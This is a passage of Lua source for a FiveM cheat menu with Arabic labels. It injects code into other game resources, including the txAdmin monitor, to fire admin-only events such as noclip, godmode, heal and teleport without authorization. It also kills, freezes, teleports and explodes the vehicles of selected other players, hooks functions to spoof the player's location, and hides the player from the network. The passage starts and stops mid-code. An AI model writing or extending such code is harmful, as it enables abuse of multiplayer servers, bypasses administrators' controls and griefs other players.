                                        MachoMenuNotification("Error", "You have no last vehicle to attach for ID " .. targetId)
                                    end
                                else
                                    MachoMenuNotification("Error", "Player not found for ID " .. targetId)
                                end
                            else
                                MachoMenuNotification("Error", "Player not found for ID " .. targetId)
                            end
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 511 then -- Teleport Selected to Me (Creative)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        local myPos = GetEntityCoords(PlayerPedId())
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    SetEntityCoords(targetPed, myPos.x + math.random(-2, 2), myPos.y + math.random(-2, 2), myPos.z, false, false, false, true)
                                    SendNotification("Creative", "Teleported player " .. targetId .. " to you!")
                                end
                            end
                        end
                    else
                        SendNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 512 then -- Freeze Selected (Creative)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    FreezeEntityPosition(targetPed, true)
                                    SendNotification("Creative", "Froze player " .. targetId)
                                end
                            end
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 513 then -- Unfreeze Selected (Creative)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    FreezeEntityPosition(targetPed, false)
                                    MachoMenuNotification("Creative", "Unfroze player " .. targetId)
                                end
                            end
                        end
                    else
                        SendNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 514 then -- Kill Selected (Creative)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    SetEntityHealth(targetPed, 0)
                                    MachoMenuNotification("Creative", "Killed player " .. targetId)
                                end
                            end
                        end
                    else
                        SendNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 515 then -- Explode Selected Vehicles (Creative)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    local vehicle = GetVehiclePedIsIn(targetPed, false)
                                    if vehicle and vehicle ~= 0 then
                                        NetworkExplodeVehicle(vehicle, true, true, false)
                                        SendNotification("Creative", "Exploded vehicle of player " .. targetId)
                                    else
                                        SendNotification("Error", "Player " .. targetId .. " not in vehicle")
                                    end
                                end
                            end
                        end
                    else
                        MachoMenuNotification("Error", "No targets selected or invalid input")
                    end
                elseif id == 516 then -- Tackle Selected Players
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            TriggerServerEvent('tackle:server:TacklePlayer', targetId)
                            SendNotification("Tackle", "تم نطحه " .. targetId)
                        end
                    else
                        SendNotification("Error", "No targets selected or invalid input")
                    end
                end
            end
        end

if tab.name == "الشخصيه" then
            if currentSection == 999 then
               if id == 63132 then
    if item.checked then
        shrinkPedEnabled = true  -- Use GLOBAL variable
        MachoInjectResource("any", [[
            if shrinkPedEnabled == nil then shrinkPedEnabled = false end
            shrinkPedEnabled = true
            local function EnableShrinkPed()
                CreateThread(function()
                    while shrinkPedEnabled and not Unloaded do
                        SetPedConfigFlag(PlayerPedId(), 223, true)
                        Wait(0)
                    end
                end)
            end
            EnableShrinkPed()
        ]])
    else
        shrinkPedEnabled = false  -- Use GLOBAL variable
        MachoInjectResource("any", [[
            shrinkPedEnabled = false
            SetPedConfigFlag(PlayerPedId(), 223, false)
        ]])
    end
    SendCurrentMenu()
    
elseif id == 63133 then
    if item.checked then
        shrinkGlitchEnabled = true  -- Use GLOBAL variable
        MachoInjectResource("any", [[
            if shrinkGlitchEnabled == nil then shrinkGlitchEnabled = false end
            shrinkGlitchEnabled = true
            local function SetPedVisualScale(ped, scale)
                local x, y, z = table.unpack(GetEntityCoords(ped))
                local right, forward, up, pos = GetEntityMatrix(ped)
                SetEntityMatrix(ped,
                    right.x * scale, right.y * scale, right.z * scale,
                    forward.x * scale, forward.y * scale, forward.z * scale,
                    up.x * scale, up.y * scale, up.z * scale,
                    x, y, z
                )
            end
            local function EnableShrinkPed()
                CreateThread(function()
                    local ped = PlayerPedId()
                    local scale = 1.0
                    local shrinking = true
                    while shrinkGlitchEnabled and not Unloaded do
                        SetPedConfigFlag(ped, 223, true)
                        if shrinking then
                            scale = scale - 0.01
                            if scale <= 0.6 then
                                shrinking = false
                            end
                        else
                            scale = scale + 0.01
                            if scale >= 1.0 then
                                shrinking = true
                            end
                        end
                        SetPedVisualScale(ped, scale)
                        Wait(0)
                    end
                    SetPedVisualScale(ped, 1.0)
                    SetPedConfigFlag(ped, 223, false)
                end)    
            end 
            EnableShrinkPed()   
        ]]) 
    else
        shrinkGlitchEnabled = false  -- Use GLOBAL variable
        MachoInjectResource("any", [[   
            shrinkGlitchEnabled = false    
            local ped = PlayerPedId()   
            Wait(200)   
            local x, y, z = table.unpack(GetEntityCoords(ped))
            local right, forward, up, pos = GetEntityMatrix(ped)
            SetEntityMatrix(ped,
                right.x, right.y, right.z,
                forward.x, forward.y, forward.z,
                up.x, up.y, up.z,
                x, y, z
            )
            SetPedConfigFlag(ped, 223, false)
        ]])
    end
    SendCurrentMenu()
    
elseif id == 63134 then
    Citizen.CreateThread(function()
        while not NetworkIsPlayerActive(PlayerId()) do
            Citizen.Wait(0)
        end
        Citizen.Wait(0) 
        local model = GetHashKey("mp_m_freemode_01")  
        RequestModel(model)
        while not HasModelLoaded(model) do
            Citizen.Wait(0)
        end
        SetPlayerModel(PlayerId(), model)
        SetModelAsNoLongerNeeded(model)
        local newPed = PlayerPedId()
        SetPedComponentVariation(newPed, 8, math.random(0, 15), 0, 2)  
        SetPedComponentVariation(newPed, 11, math.random(0, 120), 0, 2) 
        SetPedComponentVariation(newPed, 3, math.random(0, 15), 0, 2)   
        SetPedComponentVariation(newPed, 4, math.random(0, 50), 0, 2)   
        SetPedComponentVariation(newPed, 6, math.random(0, 30), 0, 2)   
        SetPedPropIndex(newPed, 0, math.random(0, 10), 0, true) 
        SetPedPropIndex(newPed, 1, math.random(0, 10), 0, true)  
    end)
    SendNotification("Outfit", "Applied random outfit!")
    
elseif id == 63135 then
    if item.checked then
        randomOutfitLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while randomOutfitLoop do
                Citizen.Wait(500)
                local newPed = PlayerPedId()
                local success, error = pcall(function()
                    SetPedComponentVariation(newPed, 8, math.random(0, 15), 0, 2)
                    SetPedComponentVariation(newPed, 11, math.random(0, 120), 0, 2)
                    SetPedComponentVariation(newPed, 3, math.random(0, 15), 0, 2)
                    SetPedComponentVariation(newPed, 4, math.random(0, 50), 0, 2)
                    SetPedComponentVariation(newPed, 6, math.random(0, 30), 0, 2)
                    SetPedPropIndex(newPed, 0, math.random(0, 10), 0, true)
                    SetPedPropIndex(newPed, 1, math.random(0, 10), 0, true)
                end)
                if not success then
                    print("Outfit error: " .. tostring(error))
                end
            end
        end)
    else
        randomOutfitLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63136 then
    if item.checked then
        invisibleLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while invisibleLoop do
                local playerPed = PlayerPedId()
                SetEntityVisible(playerPed, false, false)
                SetEntityAlpha(playerPed, 0, false)
                Citizen.Wait(100)
            end
            local playerPed = PlayerPedId()
            SetEntityVisible(playerPed, true, false)
            SetEntityAlpha(playerPed, 255, false)
        end)
    else
        invisibleLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63137 then
    if item.checked then
        fullInvisibleLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while fullInvisibleLoop do
                local playerPed = PlayerPedId()
                SetEntityVisible(playerPed, false, false)
                SetEntityAlpha(playerPed, 0, false)
                SetEntityVisibleToNetwork(playerPed, false)
                SetNetworkIdExistsOnAllMachines(NetworkGetNetworkIdFromEntity(playerPed), false)
                Citizen.Wait(100)
            end
            local playerPed = PlayerPedId()
            SetEntityVisible(playerPed, true, false)
            SetEntityAlpha(playerPed, 255, false)
            SetEntityVisibleToNetwork(playerPed, true)
            SetNetworkIdExistsOnAllMachines(NetworkGetNetworkIdFromEntity(playerPed), true)
        end)
    else
        fullInvisibleLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63138 then
    if item.checked then
        noRagdollLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while noRagdollLoop do
                local playerPed = PlayerPedId()
                SetPedCanRagdoll(playerPed, false)
                Citizen.Wait(100)
            end
            local playerPed = PlayerPedId()
            SetPedCanRagdoll(playerPed, true)
        end)
    else
        noRagdollLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63139 then
    if item.checked then
        godModeLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while godModeLoop do
                local playerPed = PlayerPedId()
                SetEntityInvincible(playerPed, true)
                SetPlayerInvincible(PlayerId(), true)
                SetEntityHealth(playerPed, GetEntityMaxHealth(playerPed))
                SetPedArmour(playerPed, GetPlayerMaxArmour(PlayerId()))
                SetEntityCanBeDamaged(playerPed, false)
                SetEntityProofs(playerPed, true, true, true, true, true, true, true, true)
                Citizen.Wait(0)
            end
            local playerPed = PlayerPedId()
            SetEntityInvincible(playerPed, false)
            SetPlayerInvincible(PlayerId(), false)
            SetEntityCanBeDamaged(playerPed, true)
            SetEntityProofs(playerPed, false, false, false, false, false, false, false, false)
        end)
    else
        godModeLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63140 then
    if item.checked then
        superJumpLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while superJumpLoop do
                SetSuperJumpThisFrame(PlayerId())
                Citizen.Wait(0)
            end
        end)
    else
        superJumpLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63141 then
    if item.checked then
        superSpeedLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while superSpeedLoop do
                local playerPed = PlayerPedId()
                SetRunSprintMultiplierForPlayer(PlayerId(), 3.0)
                SetSwimMultiplierForPlayer(PlayerId(), 3.0)
                SetPedMoveRateOverride(playerPed, 2.5)
                if IsPedRunning(playerPed) or IsPedSprinting(playerPed) then
                    local forwardVector = GetEntityForwardVector(playerPed)
                    local velocity = GetEntityVelocity(playerPed)
                    SetEntityVelocity(playerPed, 
                        velocity.x + forwardVector.x * 0.5, 
                        velocity.y + forwardVector.y * 0.5, 
                        velocity.z
                    )
                end
                Citizen.Wait(0)
            end
            local playerPed = PlayerPedId()
            SetRunSprintMultiplierForPlayer(PlayerId(), 1.0)
            SetSwimMultiplierForPlayer(PlayerId(), 1.0)
            SetPedMoveRateOverride(playerPed, 1.0)
        end)
    else
        superSpeedLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63142 then
    if item.checked then
        staminaLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while staminaLoop do
                RestorePlayerStamina(PlayerId(), 1.0)
                Citizen.Wait(100)
            end
        end)
    else
        staminaLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63143 then
    if item.checked then
        antiTpLoop = true  -- Use GLOBAL variable
        originalPosition = nil
        lastFreePosition = nil
        initializationComplete = false
        teleportCooldown = 0
        Citizen.CreateThread(function()
            Citizen.Wait(1000)
            local playerPed = PlayerPedId()
            originalPosition = GetEntityCoords(playerPed)
            lastFreePosition = originalPosition
            initializationComplete = true
            SendNotification("مضاد النقل", "حماية كشف اللاعبين مفعلة")
            while antiTpLoop do
                Citizen.Wait(50)
                if initializationComplete then
                    local playerPed = PlayerPedId()
                    local playerCoords = GetEntityCoords(playerPed)
                    local currentTime = GetGameTimer()
                    if originalPosition ~= nil then
                        local distance = #(playerCoords - originalPosition)
                        if currentTime > teleportCooldown then
                            if distance > 30.0 then
                                local nearbyPlayers = {}
                                for i = 0, 255 do
                                    if i ~= PlayerId() and NetworkIsPlayerActive(i) then
                                        local otherPlayer = GetPlayerPed(i)
                                        if DoesEntityExist(otherPlayer) then
                                            local otherPos = GetEntityCoords(otherPlayer)
                                            local distanceToOther = #(playerCoords - otherPos)
                                            if distanceToOther <= 1.0 then
                                                local playerName = GetPlayerName(i) or "Unknown"
                                                local serverId = GetPlayerServerId(i) or 0
                                                table.insert(nearbyPlayers, {
                                                    name = playerName,
                                                    serverId = serverId,
                                                    clientId = i,
                                                    distance = distanceToOther
                                                })
                                            end
                                        end
                                    end
                                end
                                if #nearbyPlayers > 0 then
                                    local safePos = lastFreePosition or originalPosition
                                    if safePos and safePos.x and safePos.y and safePos.z then
                                        SetEntityCoords(playerPed, safePos.x, safePos.y, safePos.z, false, false, false, true)
                                        SetEntityVelocity(playerPed, 0.0, 0.0, 0.0)
                                        teleportCooldown = currentTime + 1000
                                        for _, player in ipairs(nearbyPlayers) do
                                            SendNotification(" TELEPORT BLOCKED", 
                                                string.format("Prevented by: %s (ID: %d | Server: %d)", 
                                                player.name, player.clientId, player.serverId))
                                            break
                                        end
                                        Citizen.Wait(500)
                                        originalPosition = GetEntityCoords(playerPed)
                                    end
                                else
                                    if distance > 100.0 then
                                        local safePos = lastFreePosition or originalPosition
                                        if safePos and safePos.x and safePos.y and safePos.z then
                                            SetEntityCoords(playerPed, safePos.x, safePos.y, safePos.z, false, false, false, true)
                                            teleportCooldown = currentTime + 1000
                                            SendNotification("نقل مشبوه", "تم حظر النقل لمسافة طويلة")
                                            Citizen.Wait(500)
                                            originalPosition = GetEntityCoords(playerPed)
                                        end
                                    else
                                        originalPosition = playerCoords
                                        lastFreePosition = playerCoords
                                    end
                                end
                            else
                                originalPosition = playerCoords
                                if distance < 15.0 then
                                    lastFreePosition = playerCoords
                                end
                            end
                        else
                            originalPosition = playerCoords
                        end
                    else
                        originalPosition = playerCoords
                        lastFreePosition = playerCoords
                    end
                end
            end
        end)
    else
        antiTpLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63144 then
    if item.checked then
        autoResetLoop = true  -- Use GLOBAL variable
        Citizen.CreateThread(function()
            while autoResetLoop do
                local playerPed = PlayerPedId()
                SetEntityHealth(playerPed, GetEntityMaxHealth(playerPed))
                SetPedArmour(playerPed, GetPlayerMaxArmour(PlayerId()))
                ClearPedBloodDamage(playerPed)
                ClearPedWetness(playerPed)
                ClearPedEnvDirt(playerPed)
                ClearPedDamageDecalByZone(playerPed, 0, "ALL")
                ClearPedDamageDecalByZone(playerPed, 1, "ALL")
                ClearPedDamageDecalByZone(playerPed, 2, "ALL")
                ClearPedDamageDecalByZone(playerPed, 3, "ALL")
                ClearPedDamageDecalByZone(playerPed, 4, "ALL")
                ClearPedDamageDecalByZone(playerPed, 5, "ALL")
                if not IsPedInAnyVehicle(playerPed, false) then
                    ClearPedTasks(playerPed)
                    ClearPedSecondaryTask(playerPed)
                end
                ClearFacialIdleAnimOverride(playerPed)
                SetPedCanRagdoll(playerPed, true)
                SetPedCanRagdoll(playerPed, false)
                RestorePlayerStamina(PlayerId(), 1.0)
                Citizen.Wait(100)
            end
        end)
    else
        autoResetLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63145 then
    if item.checked then
        antiCarryLoop = true  -- Use GLOBAL variable
        local lastFreePosition = GetEntityCoords(PlayerPedId())
        Citizen.CreateThread(function()
            while antiCarryLoop do
                local playerPed = PlayerPedId()
                if IsEntityAttached(playerPed) then
                    local attachedTo = GetEntityAttachedTo(playerPed)
                    if DoesEntityExist(attachedTo) then
                        local isAttachedToPlayer = false
                        local carrierinfo = "Unknown"
                        for i = 0, 255 do
                            if i ~= PlayerId() and NetworkIsPlayerActive(i) then
                                local otherPlayerPed = GetPlayerPed(i)
                                if otherPlayerPed == attachedTo then
                                    isAttachedToPlayer = true
                                    local playerName = GetPlayerName(i) or "Unknown"
                                    local serverId = GetPlayerServerId(i) or 0
                                    carrierinfo = string.format("%s (ID: %d, Server: %d)", playerName, i, serverId)
                                    break
                                end
                            end
                        end
                        if isAttachedToPlayer then
                            DetachEntity(playerPed, true, true)
                            if lastFreePosition then
                                SetEntityCoords(playerPed, lastFreePosition.x, lastFreePosition.y, lastFreePosition.z, false, false, false, true)
                            end
                            ClearPedTasks(playerPed)
                            ClearPedSecondaryTask(playerPed)
                            SendNotification(" Carry & Drag BLOCKED", 
                                string.format("Prevented Carry & Drag by: %s", carrierinfo))
                        end
                    end
                else
                    local currentPos = GetEntityCoords(playerPed)
                    if not IsPedRagdoll(playerPed) and not IsPedBeingStunned(playerPed) then
                        lastFreePosition = currentPos
                    end
                end
                if IsPedBeingStunned(playerPed, 0) then
                    SetPedToRagdoll(playerPed, 1, 1, 0, 0, 0, 0)
                    ClearPedTasks(playerPed)
                end
                if GetPedConfigFlag(playerPed, 292, true) then
                    SetPedConfigFlag(playerPed, 292, false)
                end
                Citizen.Wait(100)
            end
        end)
    else
        antiCarryLoop = false  -- Use GLOBAL variable
    end
    SendCurrentMenu()
    
elseif id == 63146 then
    if item.checked then
        spoofLocationEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            Citizen.CreateThread(function()
                local originalGetEntityCoords = _G.GetEntityCoords
                _G.GetEntityCoords = function(entity, alive)
                    local playerPed = PlayerPedId()
                    if entity == playerPed then
                        return vector3(9999.0, 9999.0, 9999.0)
                    else
                        return originalGetEntityCoords(entity, alive)
                    end
                end
            end)
        ]])
SendNotification("تزييف الموقع", "تم التفعيل")
    else
        spoofLocationEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            Citizen.CreateThread(function()
                local originalGetEntityCoords = _G.GetEntityCoords
                _G.GetEntityCoords = originalGetEntityCoords
            end)
        ]])
SendNotification("تزييف الموقع", "تم الإيقاف")
    end
    SendCurrentMenu()
    
elseif id == 63147 then
    if item.checked then
        antiHeadshotEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            if antiHeadshotEnabled == nil then antiHeadshotEnabled = false end
            antiHeadshotEnabled = true
            local createThread = CreateThread
            local function EnableAntiHeadshot()
                createThread(function()
                    while antiHeadshotEnabled and not Unloaded do
                        local setPedSuffersCriticalHits = SetPedSuffersCriticalHits
                        setPedSuffersCriticalHits(PlayerPedId(), false)
                        Wait(0)
                    end
                end)
            end
            EnableAntiHeadshot()
        ]])
SendNotification("مضاد الطلقات الرأسية", "تم التفعيل")
    else
        antiHeadshotEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            antiHeadshotEnabled = false
            SetPedSuffersCriticalHits(PlayerPedId(), true)
        ]])
SendNotification("مضاد الطلقات الرأسية", "تم الإيقاف")
    end
    SendCurrentMenu()
    
elseif id == 63148 then
    if item.checked then
        antiFreezeEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            if antiFreezeEnabled == nil then antiFreezeEnabled = false end
            antiFreezeEnabled = true
            local createThread = CreateThread
            local function EnableAntiFreeze()
                createThread(function()
                    while antiFreezeEnabled and not Unloaded do
                        local freezeEntityPosition = FreezeEntityPosition
                        local clearPedTasks = ClearPedTasks
                        if IsEntityPositionFrozen(PlayerPedId()) then
                            freezeEntityPosition(PlayerPedId(), false)
                            clearPedTasks(PlayerPedId())
                        end
                        Wait(0)
                    end
                end)
            end
            EnableAntiFreeze()
        ]])
SendNotification("مضاد التجميد", "تم التفعيل")
    else
        antiFreezeEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('any', [[
            antiFreezeEnabled = false
        ]])
SendNotification("مضاد التجميد", "تم الإيقاف")  
    end
    SendCurrentMenu()
    
elseif id == 63149 then
    local resourceState = GetResourceState("monitor")
    if resourceState == "started" or resourceState == "starting" then
        SendNotification("Txadmin Found", "sucsess")
    else
        SendNotification("تم العثور على TxAdmin", "نجاح")
    end
    
elseif id == 63150 then
    MachoInjectResource('monitor', [[TriggerEvent("txcl:tpToWaypoint")]])
SendNotification("لم يتم العثور على TxAdmin", "فشل")
    
elseif id == 63151 then
    MachoInjectResource('monitor', [[TriggerEvent('txcl:heal')]])
SendNotification("نجاح", "تم الشفاء بواسطة TxAdmin")
    
elseif id == 63152 then
    MachoInjectResource('monitor', [[TriggerEvent('txcl:vehicle:boost')]])
SendNotification("نجاح", "تم تفعيل تعزيز المركبة")
    
elseif id == 63153 then
    MachoInjectResource('monitor', [[TriggerEvent('txcl:vehicle:fix')]])
SendNotification("نجاح", "تم تصليح المركبة")
    
elseif id == 63154 then
    if item.checked then
        isPlayerIdsEnabled = true
        startPlayerIdThread()
        SendNotification("عرض أيدي اللاعبين", "تم التفعيل")
    else
        isPlayerIdsEnabled = false
        SendNotification("عرض أيدي اللاعبين", "تم الإيقاف")
    end

    
elseif id == 63155 then
    if item.checked then
        txSuperjumpEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'superjump', true)]])
SendNotification("القفزة الخارقة", "تم التفعيل")

    else
        txSuperjumpEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'none', nil)]])
SendNotification("القفزة الخارقة", "تم الإيقاف")

    end
    SendCurrentMenu()
    
elseif id == 63156 then
    if item.checked then
        txNoclipEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'noclip', true)]])
SendNotification("الطيران الحر", "تم التفعيل")

    else
        txNoclipEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'none', nil)]])
SendNotification("الطيران الحر", "تم الإيقاف")
    end
    SendCurrentMenu()
    
elseif id == 63157 then
    if item.checked then
        txGodmodeEnabled = true  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'godmode', true)]])
        SendNotification("طور الإله", "تم التفعيل")
    else
        txGodmodeEnabled = false  -- Use GLOBAL variable
        MachoInjectResource('monitor', [[TriggerEvent('txcl:setPlayerMode', 'none', nil)]])
        SendNotification("طور الإله", "تم الإيقاف")
    end
    SendCurrentMenu()
end
end
end


        
if tab.name == "السيارات" then
    if currentSection == 801 then
      if id == 80101 then
    if item.checked then
        SendNotification("🚗 طور الإله للمركبة", "تم تفعيل الحماية الكاملة ✅")
        MachoInjectResource("any", [[
            vehicleGodmodeEnabled = true
            Citizen.CreateThread(function()
                while vehicleGodmodeEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 then
                        SetEntityInvincible(vehicle, true)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification("🚗 طور الإله للمركبة", "تم إيقاف الحماية ❌")
        MachoInjectResource("any", [[
            vehicleGodmodeEnabled = false
            local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
            if vehicle and vehicle ~= 0 then
                SetEntityInvincible(vehicle, false)
            end
        ]])
    end

elseif id == 80102 then
    if item.checked then
        SendNotification("⚙️ تشغيل المحرك بالقوة", "تم تفعيل المحرك الإجباري ✅")
        MachoInjectResource("any", [[
            forceVehicleEngineEnabled = true
            Citizen.CreateThread(function()
                local function ProcessVehicle(vehicle)
                    if vehicle and vehicle ~= 0 then
                        SetVehicleNeedsToBeHotwired(vehicle, false)
                        SetVehicleEngineCanDegrade(vehicle, false)
                        SetVehicleUndriveable(vehicle, false)
                        SetVehicleKeepEngineOnWhenAbandoned(vehicle, true)
                        if GetVehicleEngineHealth(vehicle) < 300.0 then
                            SetVehicleEngineHealth(vehicle, 900.0)
                        end
                        SetVehicleEngineOn(vehicle, true, true, true)
                    end
                end
                while forceVehicleEngineEnabled do
                    local ped = PlayerPedId()
                    ProcessVehicle(GetVehiclePedIsIn(ped, false))
                    ProcessVehicle(GetVehiclePedIsTryingToEnter(ped))
                    ProcessVehicle(GetVehiclePedIsIn(ped, true))
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification("⚙️ تشغيل المحرك بالقوة", "تم تعطيل المحرك الإجباري ❌")
        MachoInjectResource("any", [[
            forceVehicleEngineEnabled = false
            local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
            if vehicle and vehicle ~= 0 then
                SetVehicleKeepEngineOnWhenAbandoned(vehicle, false)
                SetVehicleEngineCanDegrade(vehicle, true)
                SetVehicleUndriveable(vehicle, false)
            end
        ]])
    end

elseif id == 80103 then
    if item.checked then
        SendNotification("🔧 تصليح المركبة التلقائي", "تم تفعيل التصليح التلقائي ✅")
        MachoInjectResource("any", [[
            vehicleAutoRepairEnabled = true
            Citizen.CreateThread(function()
                while vehicleAutoRepairEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 then
                        SetVehicleFixed(vehicle)
                        SetVehicleDirtLevel(vehicle, 0.0)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification(" تصليح المركبة التلقائي", "تم تعطيله ")
        MachoInjectResource("any", [[vehicleAutoRepairEnabled = false]])
    end

elseif id == 80104 then
    if item.checked then
        SendNotification(" تثبيت المركبة", "تم تجميد المركبة ")
        MachoInjectResource("any", [[
            freezeVehicleEnabled = true
            Citizen.CreateThread(function()
                while freezeVehicleEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 then
                        FreezeEntityPosition(vehicle, true)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification(" تثبيت المركبة", "تم إلغاء التجميد ")
        MachoInjectResource("any", [[
            freezeVehicleEnabled = false
            local vehicle = GetVehiclePedIsIn(PlayerPedId(), true)
            if vehicle and vehicle ~= 0 then
                FreezeEntityPosition(vehicle, false)
            end
        ]])
    end

elseif id == 80105 then
    if item.checked then
        SendNotification(" قفزة المركبة", "تم تفعيل القفز ")
        MachoInjectResource("any", [[
            vehicleHopEnabled = true
            Citizen.CreateThread(function()
                while vehicleHopEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 and IsDisabledControlPressed(0, 22) then
                        ApplyForceToEntity(vehicle, 1, 0.0, 0.0, 6.0, 0.0, 0.0, 0.0, 0, true, true, true, true, true)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification(" قفزة المركبة", "تم تعطيل القفز ")
        MachoInjectResource("any", [[vehicleHopEnabled = false]])
    end

elseif id == 80106 then
    if item.checked then
        SendNotification("ألوان قوس قزح", "تم تفعيل الألوان المتغيرة ✅")
        MachoInjectResource("any", [[
            rainbowVehicleEnabled = true
            Citizen.CreateThread(function()
                local function GetRainbowColor()
                    local t = GetGameTimer() / 1000
                    return {
                        r = math.floor(math.sin(t * 1.0 + 0) * 127 + 128),
                        g = math.floor(math.sin(t * 1.0 + 2) * 127 + 128),
                        b = math.floor(math.sin(t * 1.0 + 4) * 127 + 128)
                    }
                end
                while rainbowVehicleEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 and DoesEntityExist(vehicle) then
                        local c = GetRainbowColor()
                        SetVehicleCustomPrimaryColour(vehicle, c.r, c.g, c.b)
                        SetVehicleCustomSecondaryColour(vehicle, c.r, c.g, c.b)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification(" ألوان قوس قزح", "تم تعطيل الألوان ")
        MachoInjectResource("any", [[rainbowVehicleEnabled = false]])
    end

elseif id == 80107 then
    if item.checked then
        SendNotification(" وضع الانجراف", "تم تفعيل الانجراف ")
        MachoInjectResource("any", [[
            driftModeEnabled = true
            Citizen.CreateThread(function()
                while driftModeEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle ~= 0 and DoesEntityExist(vehicle) then
                        SetVehicleReduceGrip(vehicle, IsControlPressed(0, 21))
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification(" وضع الانجراف", "تم تعطيله ")
        MachoInjectResource("any", [[
            driftModeEnabled = false
            local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
            if vehicle ~= 0 and DoesEntityExist(vehicle) then
                SetVehicleReduceGrip(vehicle, false)
            end
        ]])
    end

elseif id == 80108 then
    if item.checked then
        SendNotification(" تحكم سهل بالمركبة", "تم تفعيل الوضع ")
        MachoInjectResource("any", [[
            easyHandlingEnabled = true
            Citizen.CreateThread(function()
                while easyHandlingEnabled do
                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                    if vehicle and vehicle ~= 0 then
                        SetVehicleGravityAmount(vehicle, 73.0)
                        SetVehicleStrong(vehicle, true)
                    end
                    Citizen.Wait(0)
                end
            end)
        ]])
    else
        SendNotification("تحكم سهل بالمركبة", "تم تعطيله ")
        MachoInjectResource("any", [[
            easyHandlingEnabled = false
